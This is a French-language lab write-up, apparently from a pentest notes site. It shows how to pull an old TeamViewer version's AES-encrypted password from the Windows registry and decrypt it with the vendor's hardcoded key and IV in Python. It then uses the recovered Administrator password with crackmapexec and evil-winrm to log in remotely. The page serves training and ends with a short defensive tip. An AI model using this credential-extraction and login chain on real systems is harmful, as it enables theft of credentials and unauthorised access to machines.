---
description: Extraire un mot de passe TeamViewer stocké dans le registre Windows.
icon: desktop
---

# TeamViewer - Mot de passe dans le registre

{% hint style="info" %}
Certaines anciennes versions de TeamViewer stockent un mot de passe chiffré dans le registre. Dans un lab, l'objectif est d'identifier la version, récupérer la valeur AES et la déchiffrer.
{% endhint %}

## Repérage du processus

```powershell
tasklist /svc
```

<figure><img src="../../.gitbook/assets/image (1255).png" alt=""><figcaption></figcaption></figure>

## Localisation de la clé registre

```powershell
cd HKLM:SOFTWARE\WOW6432Node\TeamViewer\Version7
(Get-ItemProperty .).SecurityPasswordAES
```

<figure><img src="../../.gitbook/assets/image (1257).png" alt=""><figcaption></figcaption></figure>

## Déchiffrement

```python
from Crypto.Cipher import AES

IV = b"\x01\x00\x01\x00\x67\x24\x4F\x43\x6E\x67\x62\xF2\x5E\xA8\xD7\x04"
key = b"\x06\x02\x00\x00\x00\xa4\x00\x00\x52\x53\x41\x31\x00\x04\x00\x00"
ciphertext = bytes([255,155,28,115,214,107,206,49,172,65,62,174,19,27,70,79,88,47,108,226,209,225,243,218,126,141,55,107,38,57,78,91])

decipher = AES.new(key, AES.MODE_CBC, IV)
print(decipher.decrypt(ciphertext).decode())
```

<figure><img src="../../.gitbook/assets/image (1258).png" alt=""><figcaption></figcaption></figure>

## Validation de l'accès

```bash
crackmapexec smb 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../.gitbook/assets/image (1259).png" alt=""><figcaption></figcaption></figure>

```bash
evil-winrm -i 10.10.10.180 -u 'Administrator' -p '!R3m0te!'
```

<figure><img src="../../.gitbook/assets/image (1260).png" alt=""><figcaption></figcaption></figure>

## À retenir

* Identifier la version exacte de TeamViewer.
* Vérifier les secrets stockés dans le registre.
* En défense, mettre à jour TeamViewer et éviter les mots de passe persistants réutilisables.
